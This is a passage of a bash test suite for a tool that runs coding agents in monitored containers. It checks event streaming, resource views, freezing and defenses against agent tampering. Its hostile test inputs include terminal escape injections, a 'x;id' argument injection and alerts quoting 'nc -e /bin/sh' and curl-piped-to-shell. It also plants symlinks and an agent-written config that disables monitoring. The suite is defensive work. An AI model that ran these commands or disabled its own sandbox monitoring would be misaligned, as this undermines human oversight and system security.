check '[[ $out == "◆ senior review  opus"* && $out == *"a red ]0;pwned  word"* && $out == *"● Bash ./test.sh"* && $out != *CUT* && $out != *000000* ]]' "peek --senior: the end of the log, the cut first line skipped"
check '[[ -z $(tr -d "\n" <<< "$out" | LC_ALL=C.UTF-8 grep "[[:cntrl:]]") && $out != *$'"'"'\xe2\x80\xae'"'"'* ]]' "peek --senior has no colors and no control characters"
check '[[ $(jq -Rr -f "$R/lib/senior-view.jq" < "$log" 2>/dev/null) == *$'"'"'\e[38;2;240;140;106m'"'"'* ]]' "the senior's tmux pane keeps its colors"
rm "$log"
# The pane target, on a real tmux: the agent's pane, also with a second one next to it.
if command -v tmux >/dev/null; then
  tmux -L cobi -f /dev/null new-session -d -s agents -n watch "sleep 30"
  tmux -L cobi new-window -t agents -n proj/login-fix "echo agent-pane; sleep 30"
  tmux -L cobi split-window -h -t agents:proj/login-fix "echo senior-pane; sleep 30"   # now the active one
  sleep 1
  check '[[ $(cobi peek login-fix) == agent-pane* ]]' "peek reads the agent's pane"
  tmux -L cobi kill-server
fi
# The activity hook, fed like Claude Code does.
hook() { printf '%s' "$2" | COBI_TASK_DIR=$(clone login-fix)/.task "$R/box/activity-hook" "$1"; }
log=$(clone login-fix)/.task/activity.jsonl
hook pre  '{"hook_event_name":"PreToolUse","tool_name":"Read","tool_input":{"file_path":"/workspace/lib/core.sh"}}'
hook post '{"hook_event_name":"PostToolUse","tool_name":"Read","tool_input":{"file_path":"/workspace/lib/core.sh"}}'
hook pre  '{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"./test.sh"}}'
hook post '{"hook_event_name":"PostToolUseFailure","tool_name":"Bash","tool_input":{"command":"./test.sh"},"error":"Exit code 1"}'
hook pre  '{"hook_event_name":"PreToolUse","tool_name":"Agent","tool_input":{"subagent_type":"reviewer","prompt":"secret"}}'
hook pre  '{"hook_event_name":"PreToolUse","tool_name":"Grep","tool_input":{"pattern":"secret"}}'
got=$(jq -r '"\(.phase) \(.tool) \(.summary) \(.ok)"' "$log")
check '[[ $got == "pre Read /workspace/lib/core.sh null
post Read /workspace/lib/core.sh true
pre Bash ./test.sh null
post Bash ./test.sh false
pre Agent reviewer null
pre Grep  null" ]]' "activity hook: one line per tool call, summary and ok"
cp "$log" "$tmp/activity"
hook pre "{\"tool_name\":\"Bash\",\"tool_input\":{\"command\":\"$(printf '%0300d' 0)\"}}"
check '[[ $(tail -n1 "$log" | jq -r ".summary | length") == 200 ]]' "activity hook cuts a command at 200 characters"
for i in {1..3000}; do echo '{}'; done > "$log"; hook pre '{"tool_name":"Bash"}'
check '[[ $(wc -l < "$log") == 2000 && $(tail -n1 "$log" | jq -r .tool) == Bash ]]' "activity hook keeps the log bounded"
check '[[ -z $(hook pre "not json") ]] && printf x | COBI_TASK_DIR=/dev/null/x "$R/box/activity-hook" pre' "activity hook never fails or prints"
cp "$tmp/activity" "$log"
# cobi events
mkdir -p "$tmp/home/.coi/audit"
coi_log=$tmp/home/.coi/audit/$(box login-fix).jsonl
{ snap 10 "./test.sh"; alert 10 400; snap 12 "./test.sh"; alert 12 450; snap 14 "npm ci"; alert 14 900
  { snap 20 "./test.sh"; alert 20 500; } | sed 's/T10:00:/T10:01:/'
  echo '{"timestamp":"2026-01-01T10:01:30Z","level":"high","title":"Sigma rule matched","description":"curl piped into a shell","evidence":{"process":{"pid":6,"command":"cut"}}}'; } > "$coi_log"
events() { HOME=$tmp/home PATH=$tmp/stubs:$PATH timeout "$@" 2>/dev/null || true; }
events 4 "$R/bin/cobi" events > "$tmp/contract/events.jsonl"
ev=$tmp/contract/events.jsonl

EVENT_SHAPE='def int: type == "number" and . == floor; def str: type == "string";
  def has_keys($k): keys == (["v","ts","task","kind"] + $k | sort);
  length > 0 and all(.[]; .v == 1 and (.ts | int) and (.task | str and test("^[^/]+/[^/]+$")) and
    if .kind == "state" then has_keys(["state"]) and (.state | IN('"$STATES"'))
    elif .kind == "activity" then has_keys(["phase","tool","summary","ok"]) and (.phase | IN("pre","post"))
      and (.tool | str) and (.summary | str) and (.ok | type | IN("boolean","null"))
    elif .kind == "audit" then has_keys(["level","title","description","suspects","repeats"])
      and ([.level, .title, .description] | all(str)) and (.suspects | type == "array" and all(str)) and (.repeats | int)
    else false end)'
check 'jq -es "$EVENT_SHAPE" "$ev" >/dev/null' "events: one object a line with the contract's fields and types"
check '[[ $(jq -r "select(.kind == \"state\") | \"\(.task) \(.state)\"" "$ev" | sort) == "proj/api needs_input
proj/docs senior
proj/login-fix working
proj/old stopped" ]]' "events: the first round has every task once"
check '[[ $(jq -r "select(.kind == \"activity\") | .task" "$ev" | sort | uniq -c | tr -d " ") == 6proj/login-fix ]]' "events: the activity log"
check '[[ $(jq -r "select(.kind == \"audit\") | \"\(.ts) \(.repeats) \(.suspects[0])\"" "$ev") == "$(date -d 2026-01-01T10:00:10Z +%s) 0 ./test.sh
$(date -d 2026-01-01T10:00:14Z +%s) 0 npm ci
$(date -d 2026-01-01T10:01:20Z +%s) 1 ./test.sh
$(date -d 2026-01-01T10:01:30Z +%s) 0 ./test.sh" ]]' "events: audit with cobi audit's suspects and folding"

# The same with hostile input.
{ snap 14 'sh -c \u001b]0;pwned\nnext‮'; alert 14 '900‮​'; snap 16 '‮'; alert 16 800; } > "$coi_log"
now=$(date +%s)
printf '%s\n' 'not json' '{"ts":"1","phase":"pre","tool":"Bash","summary":"dropped","ok":null}' \
  '{"ts":1,"phase":"pre","tool":["dropped"],"summary":"","ok":null}' '[1]' \
  '{"ts":'"$now"',"phase":"pre","tool":"Bash","summary":"\u001b]0;pwned\u0007\n\u009bx","ok":null,"leak":"dropped"}' >> "$log"
out=$(events 4 "$R/bin/cobi" events)
check 'jq -es "$EVENT_SHAPE" <<< "$out" >/dev/null && [[ $(grep -c "\"activity\"" <<< "$out") == 7 && $out != *dropped* ]]' "events: malformed activity lines and unknown keys are dropped"
check 'printable <<< "$out" && [[ $(jq -cs "[.[] | select(.kind == \"audit\") | .suspects]" <<< "$out") == "[[\"sh -c ]0;pwned next\"],[]]" ]] && [[ $(jq -r "select(.kind == \"activity\" and (.summary | test(\"pwned\"))) | .summary" <<< "$out") == "]0;pwned x" ]]' "events: no control character survives in any string"
since=$(events 3 "$R/bin/cobi" events --since "$((now - 5))")
check '[[ $(jq -r "select(.kind == \"audit\") | .ts" <<< "$since") == "" && $(jq -r "select(.kind == \"activity\") | .ts >= $((now - 5))" <<< "$since" | sort -u) == true ]]' "events --since leaves out what is older"
refused cobi events --since 'x;id'
for z in 12:00:14+02:00 04:30:14-05:30 10:00:14Z 11:00:14; do
  printf '{"timestamp":"2026-01-01T%s","level":"info","title":"t"}\n' "$z" > "$coi_log"
  check '[[ $(TZ=UTC-1 events 3 "$R/bin/cobi" events | jq "select(.kind == \"audit\") | .ts") == "$(date -d 2026-01-01T10:00:14Z +%s)" ]]' "events: time $z"
done
printf '%s\n' '{"timestamp":"2026-01-01T10:00:40Z","processes":{"processes":[]}}' \
  '{"timestamp":"2026-01-01T10:00:41Z","level":"critical","title":"Reverse shell detected","evidence":{"process":{"pid":99,"command":"nc -e /bin/sh"}}}' > "$coi_log"
check '[[ $(COBI_AUDIT_WAIT=1 events 4 "$R/bin/cobi" events | jq -c "select(.kind == \"audit\") | .suspects") == "[\"nc -e /bin/sh\"]" ]]' "events: an alert whose process snapshot never comes"
rm "$coi_log"

# The log is the agent's: no symlinks, neither the file nor its directory.
mkdir "$tmp/secret"; echo '{"ts":1,"phase":"pre","tool":"Read","summary":"SECRET","ok":null}' > "$tmp/secret/activity.jsonl"
rm "$log"; ln -s "$tmp/secret/activity.jsonl" "$log"
dir=$(clone api)/.task; mv "$dir" "$tmp/api-task"; ln -s "$tmp/secret" "$dir"
mkfifo "$(clone docs)/.task/activity.jsonl"
out=$(events 3 "$R/bin/cobi" events)
check '[[ $(grep -c "\"state\"" <<< "$out") == 4 && $out != *SECRET* ]]' "events ignores a symlinked log, a symlinked .task and a fifo"
rm "$log" "$dir" "$(clone docs)/.task/activity.jsonl"; mv "$tmp/api-task" "$dir"

# Live: new lines once (also after the hook trimmed the file), state changes, tasks that come and go; and nothing
# is left running after a kill -9.
line() { printf '{"ts":%s,"phase":"pre","tool":"Bash","summary":"%s","ok":null}\n' "$(date +%s)" "$1" >> "$log"; }
line first
HOME=$tmp/home PATH=$tmp/stubs:$PATH "$R/bin/cobi" events > "$tmp/live" 2>/dev/null & pid=$!
waitfor() { for _ in {1..100}; do grep -q "$1" "$tmp/live" && return 0; sleep 0.1; done; return 1; }
check 'waitfor first' "events: streams"
line second; check 'waitfor second' "events: a new line comes through"
echo '{"timestamp":"2026-01-01T10:00:00Z","level":"info","title":"late alert"}' > "$coi_log"
check 'waitfor "late alert"' "events: a new security event comes through"
tail -n 1 "$log" > "$tmp/trimmed"; mv "$tmp/trimmed" "$log"; line third
check 'waitfor third && [[ $(grep -c second "$tmp/live") == 1 ]]' "events: nothing twice after the log was trimmed"
status login-fix needs_input; check 'waitfor "login-fix.*needs_input"' "events: a state change"
cobi new late >/dev/null; check 'waitfor proj/late' "events: a new task"
cobi rm late --force >/dev/null; sleep 3; cobi new late >/dev/null
for _ in {1..100}; do [[ $(grep -c '"proj/late".*"state"' "$tmp/live") == 2 ]] && break; sleep 0.1; done
check '[[ $(grep -c "\"proj/late\".*\"state\"" "$tmp/live") == 2 ]]' "events: a task that went and came back"
kill -9 "$pid"; wait "$pid" 2>/dev/null || true
for _ in {1..50}; do pgrep -f "$tmp/home/.coi/audit" >/dev/null || break; sleep 0.1; done
check '! pgrep -f "$tmp/home/.coi/audit" >/dev/null' "events: its tails end with it"
cobi rm late --force >/dev/null
# cobi kill and cobi sync, with a coi and an incus that write down what they were asked.
mkdir -p "$tmp/rec"
cat > "$tmp/rec/coi" <<'EOF2'
#!/bin/sh
echo "coi $* ($(basename "${COI_CONFIG:-unset}"))" >> "$RECLOG"
EOF2
cat > "$tmp/rec/incus" <<'EOF2'
#!/bin/sh
# `incus exec <box> ... -- <command>`: log the command; pgrep says whether the agent runs (FAKE_AGENT=1).
[ "$1" != image ] || exit 1   # no project image
[ "$1" != list ] || { [ -z "$FAKE_STATE" ] || echo "$FAKE_STATE"; exit 0; }   # no container, or FAKE_STATE (FROZEN)
while [ $# -gt 0 ] && [ "$1" != -- ]; do shift; done; shift
echo "$*" >> "$RECLOG"
case $1 in
  pgrep) [ -n "$FAKE_AGENT" ] || [ -e "${FAKE_UP:-/nonexistent}" ] ;;   # FAKE_UP: the agent that cobi started
  tmux) [ "$2" != load-buffer ] || cat > "$RECLOG.said" ;;
esac
EOF2
# cobi's tmux: logs, says whether the agents session exists (FAKE_SESSION, 0 = yes), and a new window runs Claude.
cat > "$tmp/rec/tmux" <<'EOF2'
#!/bin/sh
echo "tmux $*" >> "$RECLOG.tmux"
case "$*" in
  *has-session*) exit "${FAKE_SESSION:-0}" ;;
  *new-window*) [ -z "$FAKE_UP" ] || touch "$FAKE_UP" ;;
esac
exit 0
EOF2
chmod +x "$tmp/rec/coi" "$tmp/rec/incus" "$tmp/rec/tmux"
rec() { RECLOG=$tmp/rec.log PATH=$tmp/rec:$PATH "$@"; }
: > "$tmp/rec.log"
rec cobi kill api
check '[[ $(cat "$tmp/rec.log") == "coi kill --force $(box api) (coi.toml)" ]]' "kill: coi kill --force on the task's container, with cobi's coi config"
: > "$tmp/rec.log"
refused rec cobi kill nope
refused rec cobi kill
check '[[ ! -s $tmp/rec.log ]]' "kill: an unknown task kills nothing"

# cobi top, freeze, unfreeze: a coi that answers like the real one (coi v0.19) and writes down what it was asked.
mkdir -p "$tmp/topbin"
cat > "$tmp/topbin/coi" <<'EOF2'
#!/bin/sh
echo "coi $* ($(basename "${COI_CONFIG:-unset}"))" >> "$RECLOG"
case $1 in
  top) if [ "$2" = --json ]; then cat "$TOPJSON"; else cat "$TOPPROCS"; fi ;;
  freeze|unfreeze) [ -z "$FAKE_COI_FAIL" ] ;;
esac
EOF2
chmod +x "$tmp/topbin/coi"
tp() { RECLOG=$tmp/rec.log TOPJSON=$tmp/top.json TOPPROCS=$tmp/top.procs PATH=$tmp/topbin:$tmp/stubs:$PATH "$R/bin/cobi" "$@"; }
box_usage() { jq -nc --arg n "$1" --argjson cpu "$2" --argjson mem "$3" \
  '{name: $n, workspace: "/x", cpu_percent: $cpu, memory_mb: $mem, memory_limit_mb: 8192, disk_read_mb_per_sec: 0,
    disk_write_mb_per_sec: 1.5, net_rx_mb_per_sec: 0.25, net_tx_mb_per_sec: 0.125}'; }
{ box_usage "$(box login-fix)" 140.5 2100.25   # cobi's, running
  box_usage "$(box docs)" 3 512
  box_usage coi-deadbeef-1 50 100              # someone else's container
  box_usage "$(box api)" '"140"' 100           # a string where a number belongs
  box_usage "$(box old)" 1 1                   # a task without a running container
} | jq -s . > "$tmp/top.json"
: > "$tmp/rec.log"
tp top --json > "$tmp/contract/top.jsonl"
TOP_SHAPE='def num: type == "number" and . >= 0; keys == ["cpu","disk_r","disk_w","id","mem_limit_mb","mem_mb","net_rx","net_tx","project","v"]
  and .v == 1 and (.project | type) == "string" and (.id | type) == "string" and ([.cpu, .mem_mb, .mem_limit_mb, .disk_r, .disk_w, .net_rx, .net_tx] | all(num))'
out=$(<"$tmp/contract/top.jsonl")
check '[[ $(jq -sc "map([.project, .id, .cpu, .mem_mb, .mem_limit_mb, .disk_r, .disk_w, .net_rx, .net_tx])" <<< "$out") == "[[\"proj\",\"login-fix\",140.5,2100.25,8192,0,1.5,0.25,0.125],[\"proj\",\"docs\",3,512,8192,0,1.5,0.25,0.125]]" ]]' "top --json: tasks joined by container name; others, strings and stopped tasks left out"
check 'jq -e "$TOP_SHAPE" <<< "$out" >/dev/null' "top --json: version 1 and the contract's fields and types"
check '[[ $(cat "$tmp/rec.log") == "coi top --json -i 1 (unset)" ]]' "top --json: one coi call for all containers"
out=$(cd "$tmp" && tp top --json)
check '[[ $out == *login-fix* ]]' "top --json: works in any directory"
head -c 200000 /dev/zero | tr '\0' x > "$tmp/pad"
box_usage "$(box login-fix)" 1 2 | jq --rawfile pad "$tmp/pad" '.workspace = $pad' | jq -s . > "$tmp/top.json"
check '[[ $(tp top --json | jq -r .id) == login-fix ]]' "top --json: coi output over the 128 KB limit of one argument"
box_usage "$(box login-fix)" 1 null | jq -s . > "$tmp/top.json"; check '[[ -z $(tp top --json) ]]' "top --json: a null where a number belongs drops the row"
echo '[]' > "$tmp/top.json"; check '[[ -z $(tp top --json) ]]' "top --json: no containers, no lines"
echo 'not json' > "$tmp/top.json"; check '[[ -z $(tp top --json) ]]' "top --json: coi output that is not JSON gives no lines"
echo '{"name":"x"}' > "$tmp/top.json"; check '[[ -z $(tp top --json) ]]' "top --json: not an array: no lines"
refused tp top --json x
refused tp top
refused tp top nope
refused tp top old   # no container
{ printf '[{"container":"c","pid":607009,"user":"1","cpu_percent":0,"memory_mb":15.5,"command":"/sbin/init"},'
  printf '{"container":"c","pid":609050,"user":"1","cpu_percent":1.25,"memory_mb":178.9,"command":"claude --agents {\\n  \\"r\\": \\u001b]0;pwned\\u0007x\\u202e\\ty\\n}%0400d"},' 0
  printf '{"container":"c","pid":"x","cpu_percent":9,"memory_mb":1,"command":"bad pid"},'
  printf '{"container":"c","pid":5,"cpu_percent":2.5,"memory_mb":1,"command":null}]\n'; } > "$tmp/top.procs"
: > "$tmp/rec.log"
out=$(tp top login-fix)
check '[[ $(head -n1 <<< "$out") == *PID*CPU%*"MEM MB"*COMMAND && $(sed -n 2p <<< "$out") == *"  5  "*"2.5"* && $(sed -n 3p <<< "$out") == *609050*1.3*178.9*"claude --agents { "* && $(sed -n 4p <<< "$out") == *607009* && $(wc -l <<< "$out") == 4 ]]' "top <id>: busiest first, one line per process, bad rows dropped"
check '[[ $out == *"]0;pwnedx y }"* && -z $(tr -d "\n" <<< "$out" | LC_ALL=C.UTF-8 grep "[[:cntrl:]]") && $out != *$'"'"'\xe2\x80\xae'"'"'* ]]' "top <id>: control characters of a command line are gone"
check '[[ $(sed -n 3p <<< "$out" | cut -c28- | tr -d "\n" | wc -m) == 200 ]]' "top <id>: a long command is cut at 200 characters"
check '[[ $(grep "^coi top" "$tmp/rec.log") == "coi top $(box login-fix) --json -i 1 (coi"*".toml)" ]]' "top <id>: coi top on the task's container, with cobi's coi config"
: > "$tmp/top.procs"; refused tp top login-fix
echo 'junk' > "$tmp/top.procs"; refused tp top login-fix
out=$(tp top login-fix 2>&1 || true); check '[[ $out == *"unreadable"* ]]' "top <id>: unreadable coi output is an error, not a dump"

: > "$tmp/rec.log"
tp freeze api; tp unfreeze api
check '[[ $(sed "s/ (.*//" "$tmp/rec.log") == "coi freeze $(box api)
coi unfreeze $(box api)" ]]' "freeze, unfreeze: coi freeze and unfreeze on the task's container"
: > "$tmp/rec.log"
refused tp freeze; refused tp freeze nope; refused tp unfreeze nope; refused tp freeze api x; refused tp unfreeze; refused tp freeze '../x'
check '[[ ! -s $tmp/rec.log ]]' "freeze, unfreeze: an unknown task or bad arguments freeze nothing"
mark=$COBI_STATE/tasks/proj/api/frozen-by-user
tp freeze api; check '[[ -f $mark ]]' "freeze: leaves the marker that tells watch it was you"
tp unfreeze api; check '[[ ! -e $mark ]]' "unfreeze: removes it"
FAKE_COI_FAIL=1 refused tp freeze api; check '[[ ! -e $mark ]]' "freeze: no marker when coi refused"
tp freeze api; rec cobi kill api; check '[[ ! -e $mark ]]' "kill: removes the marker"
# A frozen container: the agent's last report says working, ls and ls --json say frozen.
mkdir -p "$tmp/frz"
printf '#!/bin/sh\ncase "$*" in *csv*) echo FROZEN ;; *) echo %s ;; esac\n' "'[{\"name\":\"$(box login-fix)\",\"status\":\"Frozen\",\"last_used_at\":\"$(date -u -d '1 hour ago' +%FT%T).5Z\"}]'" > "$tmp/frz/incus"
printf '#!/bin/sh\necho "$*" >> "%s"\n' "$tmp/frz/notified" > "$tmp/frz/notify-send"
chmod +x "$tmp/frz/incus" "$tmp/frz/notify-send"
frz() { PATH=$tmp/frz:$PATH cobi "$@"; }
# One round of the checks, with notifications on (COBI_NO_COI empty), for 3 seconds.
frz_watch() { env COBI_NO_COI= PATH="$tmp/frz:$PATH" timeout 3 "$R/bin/cobi" watch >/dev/null 2>&1 </dev/null || true; }
: > "$tmp/rec.log"
out=$(env RECLOG="$tmp/rec.log" PATH="$tmp/topbin:$tmp/frz:$PATH" "$R/bin/cobi" freeze login-fix 2>&1) && out="ran: $out"
check '[[ $out == *"proj/login-fix is already frozen"* && ! -s $tmp/rec.log && ! -e $COBI_STATE/tasks/proj/login-fix/frozen-by-user ]]' "freeze: a container that is already frozen is left alone, and its freeze does not read as yours"
check '[[ $(frz ls | grep login-fix) == *" frozen "*FROZEN* ]]' "ls: a frozen container reads frozen in the state column"
mark=$COBI_STATE/tasks/proj/login-fix/frozen-by-user
check '[[ $(frz ls --json | jq -c ".tasks[] | select(.id == \"login-fix\") | [.state, .container_status, .frozen_by_user]") == "[\"frozen\",\"FROZEN\",false]" ]]' "ls --json: state frozen, and not by you"
: > "$mark"
check '[[ $(frz ls --json | jq -c ".tasks[] | select(.id == \"login-fix\") | .frozen_by_user") == true && $(front ls --json | jq -c "[.tasks[].frozen_by_user] | unique") == "[false]" ]]' "ls --json: frozen_by_user only while frozen, with the marker"
: > "$tmp/frz/notified"; frz_watch
check '! grep -q login-fix "$tmp/frz/notified"' "watch: no alarm for a freeze you ordered"
rm "$mark"; : > "$tmp/frz/notified"; frz_watch
check 'grep -q "login-fix frozen by coi security monitoring" "$tmp/frz/notified"' "watch: a freeze by coi's monitoring still alarms"
# A marker that stayed while the container runs again must not hide the next freeze by coi.
: > "$mark"; frz_watch   # login-fix is frozen in this stand-in: the marker stays
check '[[ -f $mark ]]' "watch: the marker stays while the container is frozen"
mkdir -p "$tmp/run"; printf '#!/bin/sh\necho %s\n' "'[{\"name\":\"$(box login-fix)\",\"status\":\"Running\",\"last_used_at\":\"$(date -u -d '1 hour ago' +%FT%T).5Z\"}]'" > "$tmp/run/incus"
chmod +x "$tmp/run/incus"; cp "$tmp/frz/notify-send" "$tmp/run/"
run_watch() { env COBI_NO_COI= PATH="$tmp/run:$PATH" timeout 3 "$R/bin/cobi" watch >/dev/null 2>&1 </dev/null || true; }
run_watch
check '[[ -f $mark ]]' "watch: a fresh marker stays while the container still reads as running (cobi freeze is under way)"
touch -d '2 minutes ago' "$mark"; run_watch
check '[[ ! -e $mark ]]' "watch: an old marker is forgotten once the container runs again"

# .coi/ is coi's config: the agent must not get its own one in front of coi, in its clone or in the senior's.
cfg() { mkdir -p "$1/.coi"; printf '[monitoring]\nenabled = false\n' > "$1/.coi/config.toml"; }
start() { : > "$tmp/rec.log"; rc=0; out=$(TMUX='' COBI_NO_COI='' rec cobi start "$1" 2>&1) || rc=$?; }
no_start() {
  start "$1"; local c; c=$(clone "$1")
  check '[[ $rc != 0 && $out == *"$c/.coi is not"* ]] && ! grep -q "^coi shell\|^coi run" "$tmp/rec.log"' "$2"
}
starts() { start "$1"; local c; c=$(clone "$1"); check '[[ $rc == 0 ]] && grep -q "^coi shell -w $c " "$tmp/rec.log"' "$2"; }
senior() { rc=0; out=$(PATH=$tmp/bin:$PATH cobi senior "$1" 2>&1) || rc=$?; }
no_senior() {
  local id=$1 t=$COBI_STATE/tasks/proj/$1
  rm -f "$t/senior.jsonl"; senior "$id"
  check '[[ $rc != 0 && $out == *"no senior review: .coi in ai/$id"* && ! -e $t/senior.jsonl && $(cat "$t/senior-unreviewed") == $(git -C "$t/clone" rev-parse HEAD) ]]' "$2"
}
cobi new coi >/dev/null; CO=$(clone coi)
starts coi "start: a project without .coi starts"
cfg "$CO"; no_start coi "start refuses a clone with .coi/config.toml"
rm -r "$CO/.coi"; cfg "$tmp/evil"; ln -s "$tmp/evil/.coi" "$CO/.coi"; no_start coi "start refuses .coi as a symlink"
rm "$CO/.coi"; : > "$CO/.coi"; no_start coi "start refuses .coi as a file"
rm "$CO/.coi"; mkdir "$CO/.coi"; no_start coi "start refuses an empty .coi folder"
rmdir "$CO/.coi"; cfg "$CO"; git -C "$CO" add .coi; git -C "$CO" commit -qm coi
no_senior coi "senior refuses a committed .coi"
check '[[ $(cobi diff coi) == *"review carefully"*".coi/config.toml"* ]]' "diff flags .coi as risky"
chmod a-w "$CO/.coi"; : > "$tmp/rec.log"   # survives the delete, like a locked file
COBI_NO_COI='' refused rec cobi rm coi --force
check '! grep -q "^coi run" "$tmp/rec.log"' "rm does not run coi on a clone with the agent's .coi"
chmod u+w "$CO/.coi"; cobi rm coi --force >/dev/null
check '! grep -rqE "COI_TRUST|coi +trust" "$R/bin" "$R/lib" "$R/box" "$R/coi" "$R/tmux"' "cobi never trusts a project config"
# A project with its own .coi on main: the same files pass, anything else does not.
git clone -q "$tmp/origin.git" "$tmp/own" 2>/dev/null
(cd "$tmp/own" && cfg . && git add .coi && git commit -qm coi && git push -q origin main)
git fetch -q origin
cobi new own >/dev/null; OW=$(clone own)
starts own "start: the project's own .coi, unchanged, starts"
echo a >> "$OW/f"; git -C "$OW" commit -qam work
senior own; check '[[ $rc == 0 && $out == *LGTM* ]]' "senior: the project's own .coi is reviewed"
echo '# more' >> "$OW/.coi/config.toml"; no_start own "start refuses a changed .coi"
git -C "$OW" commit -qam coi2; no_senior own "senior refuses a changed committed .coi"
git -C "$OW" reset -q --hard HEAD~1
mkdir -p "$OW/.coi/profiles/p"; : > "$OW/.coi/profiles/p/config.toml"; no_start own "start refuses an added profile"
chmod 111 "$OW/.coi/profiles"; no_start own "start refuses a directory it cannot list"
chmod 755 "$OW/.coi/profiles"; rm "$OW/.coi/profiles/p/config.toml"; no_start own "start refuses an added empty profile folder"
rm -r "$OW/.coi/profiles"
rm "$OW/.coi/config.toml"; no_start own "start refuses a deleted .coi file"
git -C "$OW" checkout -q .coi
# A newer .coi on main, merged by the agent, is the project's own too.
(cd "$tmp/own" && echo '# new' >> .coi/config.toml && git commit -qam coi3 && git push -q origin main)
git fetch -q origin
starts own "start: main changed .coi, the clone has the one of its base"
git -C "$OW" fetch -q "$COBI_PROJECTS/proj" refs/remotes/origin/main; git -C "$OW" merge -q --no-edit FETCH_HEAD
starts own "start: after the agent merged it, the new .coi"
# The agent resets its branch to an older main: that .coi is not the task's.
cobi new rw >/dev/null; RW=$(clone rw)
git -C "$RW" reset -q --hard HEAD~1
no_start rw "start refuses the older .coi of a branch reset to an old main"
echo c >> "$RW/f"; git -C "$RW" commit -qam work
no_senior rw "senior refuses it too"
# The agent's .gitattributes changes what the senior's checkout writes, with the committed .coi untouched.
git -C "$RW" reset -q --hard main
echo '.coi/** text eol=crlf' > "$RW/.gitattributes"; git -C "$RW" add .gitattributes; git -C "$RW" commit -qm attr
no_senior rw "senior refuses .coi bytes changed by .gitattributes"
cobi rm rw --force >/dev/null
# A link in the project's own .coi could point at a file the agent changes.
(cd "$tmp/own" && ln -s ../f .coi/link && git add .coi && git commit -qm link && git push -q origin main)
git fetch -q origin
cobi new ln >/dev/null
no_start ln "start refuses a symlink inside .coi, also the project's own"
echo b >> "$(clone ln)/f"; git -C "$(clone ln)" commit -qam work
no_senior ln "senior refuses a symlink inside .coi"
cobi rm own --force >/dev/null; cobi rm ln --force >/dev/null
(cd "$tmp/own" && git rm -qr .coi && git commit -qm nocoi && git push -q origin main)

git clone -q "$tmp/origin.git" "$tmp/other" 2>/dev/null
(cd "$tmp/other" && echo new > g && git add g && git commit -qm "newer main" && git push -q origin main)
new=$(git -C "$tmp/other" rev-parse HEAD)
check '[[ $(git rev-parse refs/remotes/origin/main) != $new ]]' "sync: the test starts with origin/main behind"
bundle=$(clone api)/cobi-main.bundle
tree() { find "$(clone api)/.git" -printf '%p %T@ %s\n' | sort; }
before=$(tree); : > "$tmp/rec.log"; rm -f "$tmp/rec.log.said"
rc=0; out=$(rec cobi sync api 2>&1) || rc=$?
check '[[ $rc != 0 && $out == *"starting it"*"did not start"*"cobi sync api"* && ! -e $tmp/rec.log.said && ! -e $COBI_STATE/tasks/proj/api/merge-only ]]' "sync: without an agent it still writes the bundle, tries to start it, says how to go on, and tells nobody"
check '[[ $(git bundle list-heads "$bundle") == "$new refs/remotes/origin/main" ]]' "sync: the bundle has origin's main, not your local branch"
git init -q "$tmp/agentside"
check 'git -C "$tmp/agentside" fetch -q "$bundle" +refs/remotes/origin/main:refs/remotes/host/main && [[ $(git -C "$tmp/agentside" rev-parse host/main) == $new ]]' "sync: the agent can fetch the bundle into another ref than main"
check '[[ $(tree) == "$before" ]]' "sync: nothing in the clone's .git was touched"
: > "$tmp/rec.log"
FAKE_AGENT=1 rec cobi sync api > "$tmp/out"
check '[[ $(cat "$tmp/rec.log.said") == *"git fetch /workspace/cobi-main.bundle +refs/remotes/origin/main:refs/remotes/host/main && git merge host/main"*"rm /workspace/cobi-main.bundle"* ]]' "sync: tells the agent how to merge it, with the same mechanism as say"
check 'grep -q "tmux send-keys.*Enter" "$tmp/rec.log" && grep -q "told the agent" "$tmp/out"' "sync: the message is submitted"
# A link or a lock the agent planted: the host writes nowhere else.
echo keep > "$tmp/victim"; ln -sf "$tmp/victim" "$bundle"
FAKE_AGENT=1 rec cobi sync api >/dev/null
check '[[ $(cat "$tmp/victim") == keep && ! -L $bundle && $(git bundle list-heads "$bundle") == "$new refs/remotes/origin/main" ]]' "sync: a symlink at the bundle's place is replaced, not followed"
rm -f "$bundle"; ln "$tmp/victim" "$bundle"
FAKE_AGENT=1 rec cobi sync api >/dev/null
check '[[ $(cat "$tmp/victim") == keep && $(git bundle list-heads "$bundle") == "$new refs/remotes/origin/main" ]]' "sync: a hard link at the bundle's place is not written through"
rm -f "$bundle"; mkdir "$bundle"
refused rec cobi sync api
check '[[ -d $bundle && ! -e $COBI_STATE/tasks/proj/api/cobi-main.bundle ]]' "sync: a directory in the way makes it fail and leaves no file behind"
rmdir "$bundle"
refused rec cobi sync nope
refused rec cobi sync
check '[[ ! -e $COBI_STATE/tasks/proj/nope && ! -e $COBI_STATE/tasks/proj/api/cobi-main.bundle ]]' "sync: an unknown task writes nothing"
# apply and what the host handed the agent: sync records it, apply diffs from it, --agent hands over your branch.
(cd "$tmp/other" && git pull -q origin main && seq 9 > z && git add z && git commit -qm z && git push -q origin main)
cobi new cf >/dev/null; CF=$(clone cf); REFCF=refs/task/proj/cf
sed -i 's/^5$/5agent/' "$CF/z"; git -C "$CF" commit -qam agent5
(cd "$tmp/other" && sed -i 's/^5$/5main/' z && git commit -qam main5 && git push -q origin main)
: > "$tmp/rec.log"; FAKE_AGENT=1 rec cobi sync cf >/dev/null
check '[[ $(git rev-parse $REFCF/synced) == $(git rev-parse origin/main) && $(git rev-parse $REFCF/handed/$(git rev-parse origin/main)) == $(git rev-parse origin/main) ]]' "sync writes down the commit it handed over"
# The agent merges it the way it was told, and resolves the clash on line 5 its own way.
git -C "$CF" fetch -q "$CF/cobi-main.bundle" +refs/remotes/origin/main:refs/remotes/host/main
git -C "$CF" merge -q host/main >/dev/null 2>&1 || { printf '1\n2\n3\n4\n5main+agent\n6\n7\n8\n9\n' > "$CF/z"; git -C "$CF" commit -qam merge; }
rm -f "$CF/cobi-main.bundle"
git switch -q -c cfbr origin/main                        # your branch has the newest main already
check '[[ $(git rev-parse $REFCF/applied) != $(git rev-parse origin/main) ]]' "false conflict: the task's old start is not what you have"
cobi apply cf >/dev/null
check '[[ $(git diff --cached --name-only) == z && $(git diff --cached) == *+5main+agent* && $(git diff --cached | grep -c "^[-+][^-+]") == 2 ]]' "apply after sync takes only the agent's work, not main's again (no false conflict)"
check '[[ $(git rev-parse $REFCF/applied) == $(git rev-parse $REFCF/agent) ]]' "... and counts it as applied"
git commit -qm cf1
